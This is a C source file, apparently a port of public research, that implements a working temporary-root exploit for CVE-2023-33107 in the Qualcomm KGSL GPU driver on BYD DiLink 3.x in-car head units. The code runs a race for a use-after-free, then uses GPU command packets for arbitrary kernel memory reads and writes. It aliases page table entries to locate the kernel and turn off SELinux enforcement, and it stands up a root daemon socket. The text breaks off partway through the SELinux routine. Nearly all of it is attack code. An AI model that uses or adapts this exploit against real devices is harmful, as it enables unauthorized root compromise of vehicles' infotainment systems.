/*
 * KGSL CVE-2023-33107 temporary root — BYD DiLink 3.x "15 controller"
 * (QCM6125 / trinket, Android 10, 4.14.117-perf, build 2024-08-07).
 *
 * Ported from hesenrun/byd-13-temp-root-research
 *   source/kgsl_root.c (BYD 13 controller, 4.14.117-perf, build 2025-11-25)
 * Only target-specific symbol addresses (and KERNEL_PHYS_TEXT) were changed;
 * the exploit logic is the reference implementation from TaTrap/Pixel4XL_GPU_TempRoot
 * as adapted by hesenrun.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <grp.h>
#include <inttypes.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/msg.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <sys/types.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <unistd.h>

#define KGSL_IOC_TYPE 0x09
#define KGSL_MEMFLAGS_USE_CPU_MAP 0x10000000ULL
#define KGSL_USER_MEM_TYPE_ADDR 0x00000002U
#define DEV_PATH "/dev/kgsl-3d0"
#ifdef PAGE_SIZE
#undef PAGE_SIZE
#endif
#define PAGE_SIZE 4096ULL
#define UAF_START 0x00000007001ff000ULL
#define UAF_SIZE 0x0000000010004000ULL
#define OVERLAP_START 0x00000007001fe000ULL
#define OVERLAP_SIZE 0x0000000000007000ULL
#define PLACEH_START 0x0000000710204000ULL
#define PLACEH_SIZE 0x0000000000010000ULL
#define BOGUS_START 0x0000000700204000ULL
#define WRAP_SIZE 0xffffffffffefd000ULL
#define USER_DS 0x0000007fffffffffULL
/* Offsets recovered from init_task in the relocated 4.14.117 image. */
#define SUBJECTIVE_CRED_OFFSET 0x818ULL
#define REAL_CRED_OFFSET 0x810ULL
#define COMM_OFFSET 0x820ULL
#define ADDR_LIMIT_OFFSET 0x40ULL
/* Link-time addresses recovered from boot_a (A_4.14.117_System.map). */
#define INIT_CRED_NOKASLR 0xffffff800a22da80ULL
#define ROOT_USER_NOKASLR 0xffffff800a22c530ULL
#define INIT_USER_NS_NOKASLR 0xffffff800a22c378ULL
#define INIT_GROUPS_NOKASLR 0xffffff800a22da78ULL
#define UDP_PROT_NOKASLR 0xffffff800a40dc78ULL
#define SELINUX_ENFORCING_NOKASLR 0xffffff800adab000ULL
#define LINUX_BANNER_NOKASLR 0xffffff800940002fULL
#define KERNEL_BASE_VA 0xffffff8008080000ULL
#define KERNEL_PHYS_TEXT 0x40080000ULL
#define MMAP_SPRAY_COUNT 12000
#define MMAP_SPRAY_STRIDE 0x200000ULL
#define MMAP_SPRAY_BASE 0x0000000200000000ULL
#define MAX_PT_CANDIDATES 64
#define PHYS_MASK ((1ULL << 48) - 1)
#define PAGE_MASK (~(PAGE_SIZE - 1))
#define FAIR_SCHED_CLASS_NOKASLR 0xffffff8009409820ULL
#define ROOT_TASK_GROUP_NOKASLR 0xffffff800a46d180ULL
#define SCHED_TASK_GROUP_OFFSET 0x400ULL
#define SPRAY_MAX 20000
#define SPRAY_INITIAL 16000
#define ROOT_SOCKET "kgsl_rootd"
#define CP_NOP 0x10
#define CP_MEM_WRITE 0x3d
#define CP_MEM_TO_MEM 0x73
#define KGSL_CONTEXT_NO_GMEM_ALLOC 0x00000002
#define KGSL_CONTEXT_PREAMBLE 0x00000010
#define KGSL_CMDLIST_IB 0x00000001U
#define KGSL_TIMESTAMP_RETIRED 0x00000002

struct kgsl_gpuobj_alloc {
    uint64_t size;
    uint64_t flags;
    uint64_t va_len;
    uint64_t mmapsize;
    unsigned int id;
    unsigned int metadata_len;
    uint64_t metadata;
};

struct kgsl_gpuobj_free {
    uint64_t flags;
    uint64_t priv;
    unsigned int id;
    unsigned int type;
    unsigned int len;
};

struct kgsl_map_user_mem {
    int fd;
    unsigned long gpuaddr;
    size_t len;
    size_t offset;
    unsigned long hostptr;
    unsigned int memtype;
    unsigned int flags;
};

struct kgsl_drawctxt_create {
    unsigned int flags;
    unsigned int drawctxt_id;
};

struct kgsl_drawctxt_destroy {
    unsigned int drawctxt_id;
};

struct kgsl_command_object {
    uint64_t offset;
    uint64_t gpuaddr;
    uint64_t size;
    unsigned int flags;
    unsigned int id;
};

struct kgsl_gpu_command {
    uint64_t flags;
    uint64_t cmdlist;
    unsigned int cmdsize;
    unsigned int numcmds;
    uint64_t objlist;
    unsigned int objsize;
    unsigned int numobjs;
    uint64_t synclist;
    unsigned int syncsize;
    unsigned int numsyncs;
    unsigned int context_id;
    unsigned int timestamp;
};

struct kgsl_cmdstream_readtimestamp_ctxtid {
    unsigned int context_id;
    unsigned int type;
    unsigned int timestamp;
};

struct kgsl_gpuobj_info {
    uint64_t gpuaddr;
    uint64_t flags;
    uint64_t size;
    uint64_t va_len;
    uint64_t va_addr;
    unsigned int id;
};

#define IOCTL_KGSL_GPUOBJ_ALLOC _IOWR(KGSL_IOC_TYPE, 0x45, struct kgsl_gpuobj_alloc)
#define IOCTL_KGSL_GPUOBJ_FREE _IOW(KGSL_IOC_TYPE, 0x46, struct kgsl_gpuobj_free)
#define IOCTL_KGSL_MAP_USER_MEM _IOWR(KGSL_IOC_TYPE, 0x15, struct kgsl_map_user_mem)
#define IOCTL_KGSL_DRAWCTXT_CREATE _IOWR(KGSL_IOC_TYPE, 0x13, struct kgsl_drawctxt_create)
#define IOCTL_KGSL_DRAWCTXT_DESTROY _IOW(KGSL_IOC_TYPE, 0x14, struct kgsl_drawctxt_destroy)
#define IOCTL_KGSL_CMDSTREAM_READTIMESTAMP_CTXTID \
    _IOWR(KGSL_IOC_TYPE, 0x16, struct kgsl_cmdstream_readtimestamp_ctxtid)
#define IOCTL_KGSL_GPUOBJ_INFO _IOWR(KGSL_IOC_TYPE, 0x47, struct kgsl_gpuobj_info)
#define IOCTL_KGSL_GPU_COMMAND _IOWR(KGSL_IOC_TYPE, 0x4a, struct kgsl_gpu_command)

struct race_state {
    int fd;
    volatile int ready;
    volatile int started;
    volatile int result;
    volatile int error;
};

struct resources {
    unsigned int uaf_id;
    unsigned int overlap_id;
    unsigned int placeholder_id;
    uint64_t uaf_mmapsize;
    uint64_t overlap_mmapsize;
    uint64_t placeholder_mmapsize;
    void *uaf_mapping;
    void *overlap_mapping;
    void *placeholder_mapping;
    void *bogus_mapping;
};

struct spray_slot {
    pid_t pid;
    volatile int action;
};

struct shared_state {
    struct spray_slot slots[SPRAY_MAX];
    volatile int stage;
    volatile int root_result;
    volatile int child_step;
    volatile int observed_uid;
    volatile int daemon_stage;
    volatile int daemon_errno;
    volatile unsigned int sid_seq;
    volatile unsigned int sid_ack;
    volatile int sid_result;
    volatile unsigned int current_sid;
    volatile pid_t broker_pid;
    volatile unsigned int command_seq;
    volatile unsigned int command_done;
    volatile unsigned int command_ack;
    volatile int child_status;
    volatile int exec_stage;
    volatile int exec_errno;
    volatile int eventfd_ready;
    char command[4096];
    volatile int selected_index;
    volatile uint64_t task_list;
    volatile uint64_t own_task;
    volatile uint64_t init_task;
    volatile uint64_t cred;
    volatile uint64_t kaslr_slide;
    char selected_comm[16];
    char error[128];
    volatile int selinux_mode;
    volatile int selinux_fs_attempted;
    volatile int selinux_fs_success;
    volatile int selinux_fs_errno;
    volatile int selinux_enforce_after;
    char selinux_context[64];
};

struct gpu_state {
    int fd;
    unsigned int context_id;
    unsigned int ib_id;
    unsigned int dst_id;
    uint64_t ib_mmapsize;
    uint64_t dst_mmapsize;
    uint64_t ib_gpu;
    uint64_t dst_gpu;
    void *ib_mapping;
    void *dst_mapping;
};

static int root_listener = -1;
static int root_log_fd = -1;
static int root_null_fd = -1;

enum selinux_mode {
    SELINUX_MODE_FS = 0,
    SELINUX_MODE_PAGE = 1,
    SELINUX_MODE_OFF = 2,
    SELINUX_MODE_AUTO = 3,
};

static int g_selinux_mode = SELINUX_MODE_FS;

static const char *selinux_mode_name(int mode)
{
    switch (mode) {
    case SELINUX_MODE_FS:
        return "fs";
    case SELINUX_MODE_PAGE:
        return "page";
    case SELINUX_MODE_OFF:
        return "off";
    case SELINUX_MODE_AUTO:
        return "auto";
    default:
        return "unknown";
    }
}

static int parse_selinux_mode_env(void)
{
    const char *value = getenv("KGSL_SELINUX_MODE");
    if (value == NULL || value[0] == '\0')
        return SELINUX_MODE_FS;
    if (strcmp(value, "fs") == 0)
        return SELINUX_MODE_FS;
    if (strcmp(value, "page") == 0)
        return SELINUX_MODE_PAGE;
    if (strcmp(value, "off") == 0)
        return SELINUX_MODE_OFF;
    if (strcmp(value, "auto") == 0)
        return SELINUX_MODE_AUTO;
    fprintf(stderr, "unknown KGSL_SELINUX_MODE=%s; using fs\n", value);
    return SELINUX_MODE_FS;
}

static char read_enforce_mode(void)
{
    char mode = '?';
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
    if (fd >= 0) {
        if (read(fd, &mode, 1) != 1)
            mode = '?';
        close(fd);
    }
    return mode;
}

static void record_self_selinux_context(struct shared_state *shared)
{
    int fd = open("/proc/self/attr/current", O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        snprintf(shared->selinux_context, sizeof(shared->selinux_context),
                 "open-error-%d", errno);
        return;
    }
    ssize_t got = read(fd, shared->selinux_context,
                       sizeof(shared->selinux_context) - 1);
    close(fd);
    if (got < 0) {
        snprintf(shared->selinux_context, sizeof(shared->selinux_context),
                 "read-error-%d", errno);
        return;
    }
    shared->selinux_context[got] = '\0';
    while (got > 0 && (shared->selinux_context[got - 1] == '\n' ||
                       shared->selinux_context[got - 1] == '\r'))
        shared->selinux_context[--got] = '\0';
}
static int root_output_pipe[2] = {-1, -1};
static int socket_fds[16384];

struct pt_candidate {
    uint64_t gpu_va;
    uint64_t original;
    uint64_t alias;
};

static struct pt_candidate pt_candidates[MAX_PT_CANDIDATES];
static unsigned int pt_candidate_count;
static uint8_t mmap_sig[5] = {1, 3, 5, 7, 9};

static void free_object(int fd, unsigned int *id) {
    struct kgsl_gpuobj_free req = {0};
    if (*id == 0)
        return;
    req.id = *id;
    if (ioctl(fd, IOCTL_KGSL_GPUOBJ_FREE, &req) != 0)
        fprintf(stderr, "free id=%u failed: %s\n", *id, strerror(errno));
    *id = 0;
}

static void *map_object(int fd, unsigned int id, uint64_t size, uint64_t address) {
    return mmap((void *)(uintptr_t)address, size, PROT_READ | PROT_WRITE,
                MAP_SHARED | MAP_FIXED, fd, (off_t)id << 12);
}

static int allocate_object(int fd, uint64_t size, unsigned int *id, uint64_t *mmapsize) {
    struct kgsl_gpuobj_alloc req = {
        .size = size,
        .flags = KGSL_MEMFLAGS_USE_CPU_MAP,
    };
    if (ioctl(fd, IOCTL_KGSL_GPUOBJ_ALLOC, &req) != 0)
        return -1;
    *id = req.id;
    *mmapsize = req.mmapsize;
    return 0;
}

static void *bogus_racer(void *argument) {
    struct race_state *state = argument;
    struct kgsl_map_user_mem req = {
        .fd = -1,
        .gpuaddr = 0,
        .len = WRAP_SIZE,
        .offset = 0,
        .hostptr = BOGUS_START,
        .memtype = KGSL_USER_MEM_TYPE_ADDR,
        .flags = KGSL_MEMFLAGS_USE_CPU_MAP,
    };

    while (!__atomic_load_n(&state->ready, __ATOMIC_ACQUIRE))
        __asm__ __volatile__("" ::: "memory");
    __atomic_store_n(&state->started, 1, __ATOMIC_RELEASE);
    state->result = ioctl(state->fd, IOCTL_KGSL_MAP_USER_MEM, &req);
    state->error = errno;
    __atomic_thread_fence(__ATOMIC_RELEASE);
    return NULL;
}

static void unmap_resource(void **mapping, uint64_t size) {
    if (*mapping != NULL && *mapping != MAP_FAILED) {
        munmap(*mapping, size);
        *mapping = NULL;
    }
}

static void cleanup(int fd, struct resources *res) {
    unmap_resource(&res->overlap_mapping, res->overlap_mmapsize);
    unmap_resource(&res->placeholder_mapping, res->placeholder_mmapsize);
    unmap_resource(&res->uaf_mapping, res->uaf_mmapsize);
    unmap_resource(&res->bogus_mapping, PAGE_SIZE * 3);
    free_object(fd, &res->overlap_id);
    free_object(fd, &res->placeholder_id);
    free_object(fd, &res->uaf_id);
}

static int attempt(unsigned int delay_us, int *won, int *kept_fd, struct resources *kept_res) {
    struct resources res = {0};
    struct race_state state = {
        .result = -1000,
    };
    pthread_t thread;
    int thread_started = 0;
    int overlap_errno = 0;
    int fd = -1;
    int rc = -1;

    *won = 0;
    *kept_fd = -1;
    fd = open(DEV_PATH, O_RDWR | O_CLOEXEC);
    if (fd < 0) {
        fprintf(stderr, "open failed: %s\n", strerror(errno));
        return -1;
    }

    if (allocate_object(fd, UAF_SIZE, &res.uaf_id, &res.uaf_mmapsize) != 0) {
        fprintf(stderr, "UAF alloc failed: %s\n", strerror(errno));
        goto out;
    }
    if (allocate_object(fd, OVERLAP_SIZE, &res.overlap_id, &res.overlap_mmapsize) != 0) {
        fprintf(stderr, "OVERLAP alloc failed: %s\n", strerror(errno));
        goto out;
    }
    res.uaf_mapping = map_object(fd, res.uaf_id, res.uaf_mmapsize, UAF_START);
    if (res.uaf_mapping == MAP_FAILED) {
        fprintf(stderr, "UAF mmap failed: %s\n", strerror(errno));
        goto out;
    }
    for (uint64_t offset = 0; offset < res.uaf_mmapsize; offset += PAGE_SIZE)
        ((volatile unsigned char *)res.uaf_mapping)[offset] = 1;
    unmap_resource(&res.uaf_mapping, res.uaf_mmapsize);

    res.bogus_mapping = mmap((void *)(uintptr_t)BOGUS_START, PAGE_SIZE * 3,
                             PROT_READ | PROT_WRITE,
                             MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    if (res.bogus_mapping == MAP_FAILED) {
        fprintf(stderr, "BOGUS anonymous mmap failed: %s\n", strerror(errno));
        goto out;
    }
    for (unsigned int i = 0; i < 3; ++i)
        ((volatile unsigned char *)res.bogus_mapping)[i * PAGE_SIZE] = 1;

    if (allocate_object(fd, PLACEH_SIZE, &res.placeholder_id, &res.placeholder_mmapsize) != 0) {
        fprintf(stderr, "PLACEHOLDER alloc failed: %s\n", strerror(errno));
        goto out;
    }
    res.placeholder_mapping = map_object(fd, res.placeholder_id,
                                         res.placeholder_mmapsize, PLACEH_START);
    if (res.placeholder_mapping == MAP_FAILED) {
        fprintf(stderr, "PLACEHOLDER mmap failed: %s\n", strerror(errno));
        goto out;
    }

    state.fd = fd;
    if (pthread_create(&thread, NULL, bogus_racer, &state) != 0) {
        fprintf(stderr, "pthread_create failed\n");
        goto out;
    }
    thread_started = 1;
    __atomic_store_n(&state.ready, 1, __ATOMIC_RELEASE);
    while (!__atomic_load_n(&state.started, __ATOMIC_ACQUIRE))
        sched_yield();
    if (delay_us != 0)
        usleep(delay_us);
    res.overlap_mapping = map_object(fd, res.overlap_id,
                                     res.overlap_mmapsize, OVERLAP_START);
    overlap_errno = errno;
    pthread_join(thread, NULL);
    thread_started = 0;

    printf("overlap=%s errno=%d bogus_result=%d bogus_errno=%d ids=%u/%u/%u\n",
           res.overlap_mapping == MAP_FAILED ? "FAILED" : "MAPPED",
           res.overlap_mapping == MAP_FAILED ? overlap_errno : 0,
           state.result, state.error, res.uaf_id, res.overlap_id, res.placeholder_id);
    fflush(stdout);
    if (res.overlap_mapping == MAP_FAILED && overlap_errno == ENODEV) {
        *won = 1;
        rc = 0;
    }

out:
    if (thread_started) {
        __atomic_store_n(&state.ready, 1, __ATOMIC_RELEASE);
        pthread_join(thread, NULL);
    }
    if (*won && rc == 0) {
        *kept_fd = fd;
        *kept_res = res;
        return 0;
    }
    cleanup(fd, &res);
    close(fd);
    return rc;
}

static int run_exploit(int fd, struct resources *res, unsigned int delay_us,
                       struct shared_state *shared);
static int prepare_root_socket(void);
static int run_client(int argc, char **argv);
static int hold_memory_pressure(size_t size);

int main(int argc, char **argv) {
    unsigned int attempts = 20;
    unsigned int delay_us = 10;
    unsigned int prepress_mb = 0;
    const char *prepress_env = getenv("KGSL_PREPRESS_MB");
    int fd = -1;
    struct resources res = {0};
    struct shared_state *shared;
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    g_selinux_mode = parse_selinux_mode_env();
    if (prepress_env != NULL && prepress_env[0] != '\0')
        prepress_mb = (unsigned int)strtoul(prepress_env, NULL, 0);

    if (argc > 1 && strcmp(argv[1], "su") == 0)
        return run_client(argc - 1, argv + 1);
    if (argc > 1)
        attempts = (unsigned int)strtoul(argv[1], NULL, 0);
    if (argc > 2)
        delay_us = (unsigned int)strtoul(argv[2], NULL, 0);
    shared = mmap(NULL, sizeof(*shared), PROT_READ | PROT_WRITE,
                  MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (shared == MAP_FAILED) {
        fprintf(stderr, "shared mmap failed: %s\n", strerror(errno));
        return 1;
    }
    memset(shared, 0, sizeof(*shared));
    root_listener = prepare_root_socket();
    root_log_fd = open("/data/local/tmp/kgsl_rootd.log",
                       O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0666);
    root_null_fd = open("/dev/null", O_RDWR | O_CLOEXEC);
    if (root_listener < 0 || root_log_fd < 0 || root_null_fd < 0) {
        fprintf(stderr, "prepare root resources failed: %s\n", strerror(errno));
        return 1;
    }
    printf("pid=%d attempts=%u delay_us=%u\n", getpid(), attempts, delay_us);

    for (unsigned int i = 1; i <= attempts; ++i) {
        int won = 0;
        printf("attempt=%u\n", i);
        if (attempt(delay_us, &won, &fd, &res) == 0 && won) {
            int rc;
            printf("RACE_WON attempt=%u delay_us=%u\n", i, delay_us);
            if (prepress_mb != 0) {
                printf("PREPRESSURE_START mb=%u\n", prepress_mb);
                if (hold_memory_pressure((size_t)prepress_mb * 1024U * 1024U) != 0)
                    printf("PREPRESSURE_FAILED errno=%d\n", errno);
                else
                    printf("PREPRESSURE_HELD mb=%u\n", prepress_mb);
            }
            free_object(fd, &res.uaf_id);
            rc = run_exploit(fd, &res, delay_us, shared);
            cleanup(fd, &res);
            close(fd);
            if (rc == 0)
                printf("ROOT_DAEMON_DETACHED\n");
            munmap(shared, sizeof(*shared));
            return rc;
        }
        usleep(1000000);
    }
    printf("RACE_NOT_WON\n");
    close(root_listener);
    close(root_log_fd);
    close(root_null_fd);
    munmap(shared, sizeof(*shared));
    return 1;
}

static void selected_child(struct shared_state *shared, int index);

static inline uint32_t pm4_parity(uint32_t value) {
    return (0x9669u >> (0x0fu & (value ^ (value >> 4) ^ (value >> 8) ^
                                (value >> 12) ^ (value >> 16) ^ (value >> 20) ^
                                (value >> 24) ^ (value >> 28)))) & 1u;
}

static inline uint32_t cp_type7_packet(uint32_t opcode, uint32_t count) {
    return (7u << 28) | (count & 0x3fffu) | (pm4_parity(count) << 15) |
           ((opcode & 0x7fu) << 16) | (pm4_parity(opcode) << 23);
}

static inline void split64(uint64_t address, uint32_t *low, uint32_t *high) {
    *low = (uint32_t)address;
    *high = (uint32_t)(address >> 32);
}

static int wait_timestamp(int fd, unsigned int context_id, unsigned int target) {
    struct kgsl_cmdstream_readtimestamp_ctxtid req = {
        .context_id = context_id,
        .type = KGSL_TIMESTAMP_RETIRED,
    };
    for (unsigned int spins = 0; spins < 100000; ++spins) {
        if (ioctl(fd, IOCTL_KGSL_CMDSTREAM_READTIMESTAMP_CTXTID, &req) != 0)
            return -1;
        if (req.timestamp >= target)
            return 0;
        usleep(100);
    }
    errno = ETIMEDOUT;
    return -1;
}

static int gpu_setup(struct gpu_state *gpu, int fd) {
    struct kgsl_drawctxt_create context = {
        .flags = KGSL_CONTEXT_PREAMBLE | KGSL_CONTEXT_NO_GMEM_ALLOC,
    };
    struct kgsl_gpuobj_info info = {0};
    memset(gpu, 0, sizeof(*gpu));
    gpu->fd = fd;
    if (ioctl(fd, IOCTL_KGSL_DRAWCTXT_CREATE, &context) != 0)
        return -1;
    gpu->context_id = context.drawctxt_id;
    if (allocate_object(fd, PAGE_SIZE * 8, &gpu->ib_id, &gpu->ib_mmapsize) != 0)
        return -1;
    gpu->ib_mapping = mmap(NULL, gpu->ib_mmapsize, PROT_READ | PROT_WRITE,
                           MAP_SHARED, fd, (off_t)gpu->ib_id << 12);
    if (gpu->ib_mapping == MAP_FAILED)
        return -1;
    info.id = gpu->ib_id;
    if (ioctl(fd, IOCTL_KGSL_GPUOBJ_INFO, &info) != 0)
        return -1;
    gpu->ib_gpu = info.gpuaddr;
    if (allocate_object(fd, PAGE_SIZE, &gpu->dst_id, &gpu->dst_mmapsize) != 0)
        return -1;
    gpu->dst_mapping = mmap(NULL, gpu->dst_mmapsize, PROT_READ | PROT_WRITE,
                            MAP_SHARED, fd, (off_t)gpu->dst_id << 12);
    if (gpu->dst_mapping == MAP_FAILED)
        return -1;
    memset(&info, 0, sizeof(info));
    info.id = gpu->dst_id;
    if (ioctl(fd, IOCTL_KGSL_GPUOBJ_INFO, &info) != 0)
        return -1;
    gpu->dst_gpu = info.gpuaddr;
    return gpu->ib_gpu != 0 && gpu->dst_gpu != 0 ? 0 : -1;
}

static void gpu_cleanup(struct gpu_state *gpu) {
    struct kgsl_drawctxt_destroy destroy = {
        .drawctxt_id = gpu->context_id,
    };
    if (gpu->dst_mapping != NULL && gpu->dst_mapping != MAP_FAILED)
        munmap(gpu->dst_mapping, gpu->dst_mmapsize);
    if (gpu->ib_mapping != NULL && gpu->ib_mapping != MAP_FAILED)
        munmap(gpu->ib_mapping, gpu->ib_mmapsize);
    free_object(gpu->fd, &gpu->dst_id);
    free_object(gpu->fd, &gpu->ib_id);
    if (gpu->context_id != 0)
        ioctl(gpu->fd, IOCTL_KGSL_DRAWCTXT_DESTROY, &destroy);
}

static int gpu_submit(struct gpu_state *gpu, size_t bytes) {
    struct kgsl_command_object object = {
        .gpuaddr = gpu->ib_gpu,
        .size = bytes,
        .flags = KGSL_CMDLIST_IB,
        .id = gpu->ib_id,
    };
    struct kgsl_gpu_command command = {
        .cmdlist = (uint64_t)(uintptr_t)&object,
        .cmdsize = sizeof(object),
        .numcmds = 1,
        .context_id = gpu->context_id,
    };
    msync(gpu->ib_mapping, bytes, MS_SYNC);
    if (ioctl(gpu->fd, IOCTL_KGSL_GPU_COMMAND, &command) != 0)
        return -1;
    return wait_timestamp(gpu->fd, gpu->context_id, command.timestamp);
}

static int gpu_read_page(struct gpu_state *gpu, uint64_t source, void *output) {
    uint32_t *command = gpu->ib_mapping;
    size_t dword = 0;
    memset(gpu->dst_mapping, 0, PAGE_SIZE);
    command[dword++] = cp_type7_packet(CP_NOP, 0);
    for (unsigned int i = 0; i < 1024; ++i) {
        uint32_t dst_low, dst_high, src_low, src_high;
        split64(gpu->dst_gpu + (uint64_t)i * 4, &dst_low, &dst_high);
        split64(source + (uint64_t)i * 4, &src_low, &src_high);
        command[dword++] = cp_type7_packet(CP_MEM_TO_MEM, 5);
        command[dword++] = 0;
        command[dword++] = dst_low;
        command[dword++] = dst_high;
        command[dword++] = src_low;
        command[dword++] = src_high;
    }
    command[dword++] = cp_type7_packet(CP_NOP, 0);
    if (gpu_submit(gpu, dword * 4) != 0)
        return -1;
    msync(gpu->dst_mapping, PAGE_SIZE, MS_SYNC | MS_INVALIDATE);
    memcpy(output, gpu->dst_mapping, PAGE_SIZE);
    return 0;
}

static int gpu_read64(struct gpu_state *gpu, uint64_t source, uint64_t *value) {
    uint32_t *command = gpu->ib_mapping;
    uint32_t low, high;
    size_t dword = 0;
    memset(gpu->dst_mapping, 0, 16);
    command[dword++] = cp_type7_packet(CP_NOP, 0);
    for (unsigned int i = 0; i < 2; ++i) {
        uint32_t dst_low, dst_high, src_low, src_high;
        split64(gpu->dst_gpu + i * 4, &dst_low, &dst_high);
        split64(source + i * 4, &src_low, &src_high);
        command[dword++] = cp_type7_packet(CP_MEM_TO_MEM, 5);
        command[dword++] = 0;
        command[dword++] = dst_low;
        command[dword++] = dst_high;
        command[dword++] = src_low;
        command[dword++] = src_high;
    }
    if (gpu_submit(gpu, dword * 4) != 0)
        return -1;
    msync(gpu->dst_mapping, 16, MS_SYNC | MS_INVALIDATE);
    low = ((uint32_t *)gpu->dst_mapping)[0];
    high = ((uint32_t *)gpu->dst_mapping)[1];
    *value = ((uint64_t)high << 32) | low;
    return 0;
}

static int gpu_write64(struct gpu_state *gpu, uint64_t target, uint64_t value) {
    uint32_t *command = gpu->ib_mapping;
    size_t dword = 0;
    for (unsigned int i = 0; i < 4; ++i)
        command[dword++] = cp_type7_packet(CP_NOP, 0);
    for (unsigned int i = 0; i < 2; ++i) {
        uint32_t low, high;
        split64(target + i * 4, &low, &high);
        command[dword++] = cp_type7_packet(CP_MEM_WRITE, 3);
        command[dword++] = low;
        command[dword++] = high;
        command[dword++] = i == 0 ? (uint32_t)value : (uint32_t)(value >> 32);
    }
    for (unsigned int i = 0; i < 4; ++i)
        command[dword++] = cp_type7_packet(CP_NOP, 0);
    return gpu_submit(gpu, dword * 4);
}

static unsigned int mmap_spray_done;

static int create_mmap_spray(void) {
    mmap_spray_done = 0;
    for (unsigned int i = 0; i < MMAP_SPRAY_COUNT; ++i) {
        uint8_t *base = (uint8_t *)(uintptr_t)(MMAP_SPRAY_BASE +
                                              (uint64_t)i * MMAP_SPRAY_STRIDE);
        for (unsigned int j = 0; j < 5; ++j) {
            uint8_t *address = base + mmap_sig[j] * PAGE_SIZE;
            void *mapping = mmap(address, PAGE_SIZE, PROT_READ | PROT_WRITE,
                                 MAP_SHARED | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
            if (mapping != address)
                return -1;
            *(volatile uint8_t *)address = mmap_sig[j];
        }
        mmap_spray_done = i + 1;
    }
    return 0;
}

static void free_mmap_spray(void) {
    for (unsigned int i = 0; i < mmap_spray_done; ++i) {
        uint8_t *base = (uint8_t *)(uintptr_t)(MMAP_SPRAY_BASE +
                                              (uint64_t)i * MMAP_SPRAY_STRIDE);
        for (unsigned int j = 0; j < 5; ++j)
            munmap(base + mmap_sig[j] * PAGE_SIZE, PAGE_SIZE);
    }
    mmap_spray_done = 0;
}

static void trim_mmap_spray(uint8_t *keep) {
    for (unsigned int i = 0; i < mmap_spray_done; ++i) {
        uint8_t *base = (uint8_t *)(uintptr_t)(MMAP_SPRAY_BASE +
                                              (uint64_t)i * MMAP_SPRAY_STRIDE);
        for (unsigned int j = 0; j < 5; ++j) {
            uint8_t *address = base + mmap_sig[j] * PAGE_SIZE;
            if (address != keep)
                munmap(address, PAGE_SIZE);
        }
    }
    mmap_spray_done = 0;
}

static uint8_t *find_pte_alias(void) {
    for (unsigned int i = 0; i < mmap_spray_done; ++i) {
        uint8_t *base = (uint8_t *)(uintptr_t)(MMAP_SPRAY_BASE +
                                              (uint64_t)i * MMAP_SPRAY_STRIDE);
        uint8_t *address = base + mmap_sig[0] * PAGE_SIZE;
        if (*(volatile uint8_t *)address == mmap_sig[1])
            return address;
    }
    return NULL;
}

static int disable_selinux_via_pagetables(struct gpu_state *gpu) {
    for (unsigned int i = 0; i < pt_candidate_count; ++i) {
        struct pt_candidate *candidate = &pt_candidates[i];
        if (gpu_write64(gpu, candidate->gpu_va + 8, candidate->alias) != 0)
            return -1;
        usleep(200000);
        uint8_t *target = find_pte_alias();
        if (target == NULL) {
            gpu_write64(gpu, candidate->gpu_va + 8, candidate->original);
            continue;
        }
        printf("PTE_ALIAS_FOUND candidate=%u target=%p\n", i, target);
        trim_mmap_spray(target);
        static const uint64_t bases[] = {
            0x80080000ULL, 0x40080000ULL, 0x88080000ULL,
            0x90080000ULL, 0x80000000ULL, 0x40000000ULL,
            0x88000000ULL, 0x100000000ULL, 0x400000000ULL,
            0x800000000ULL, 0x10000000ULL, 0x20000000ULL,
            0x60000000ULL, 0x70000000ULL, 0x90000000ULL,
            0xa0000000ULL,
        };
        static const char banner_prefix[] = "Linux version 4.14.117-perf";
        const uint64_t pfn_mask = PHYS_MASK & PAGE_MASK;
        const uint64_t banner_delta = LINUX_BANNER_NOKASLR - KERNEL_BASE_VA;
        const uint64_t enforcing_delta = SELINUX_ENFORCING_NOKASLR - KERNEL_BASE_VA;
        uint8_t probe[64];
        int disabled = 0;
        for (unsigned int base_index = 0; base_index < sizeof(bases) / sizeof(bases[0]); ++base_index) {
            uint64_t banner_physical = bases[base_index] + banner_delta;
            uint64_t banner_mapped = ((candidate->original & ~pfn_mask) |
                                      (banner_physical & pfn_mask) | 0x400ULL);
            uint64_t enforcing_physical;
            uint64_t enforcing_mapped;
            size_t banner_offset;
            size_t enforcing_offset;
            uint32_t enforcing_value;
            uint32_t ss_initialized_value;
            char mode;

            if (gpu_write64(gpu, candidate->gpu_va + 8, banner_mapped) != 0)
                return -1;
            usleep(400000);
            if (mprotect(target, PAGE_SIZE, PROT_READ | PROT_WRITE) != 0)
                return -1;
            banner_offset = (size_t)(banner_physical & 0xfffULL);
            memset(probe, 0, sizeof(probe));
            memcpy(probe, target + banner_offset, 64);
            printf("KERNEL_BASE_CANDIDATE base=0x%llx banner_match=%d\n",
                   (unsigned long long)bases[base_index],
                   memcmp(probe, banner_prefix, sizeof(banner_prefix) - 1) == 0);
            if (memcmp(probe, banner_prefix, sizeof(banner_prefix) - 1) != 0)
                continue;
            printf("KERNEL_PHYS_BASE_FOUND base=0x%llx\n",
                   (unsigned long long)bases[base_index]);

            enforcing_physical = bases[base_index] + enforcing_delta;
            enforcing_mapped = ((candidate->original & ~pfn_mask) |
                                (enforcing_physical & pfn_mask) | 0x400ULL);
            if (gpu_write64(gpu, candidate->gpu_va + 8, enforcing_mapped) != 0)
                return -1;
            usleep(400000);
            if (mprotect(target, PAGE_SIZE, PROT_READ | PROT_WRITE) != 0)
                return -1;
            enforcing_offset = (size_t)(enforcing_physical & 0xfffULL);
            memcpy(&enforcing_value, target + enforcing_offset, sizeof(enforcing_value));
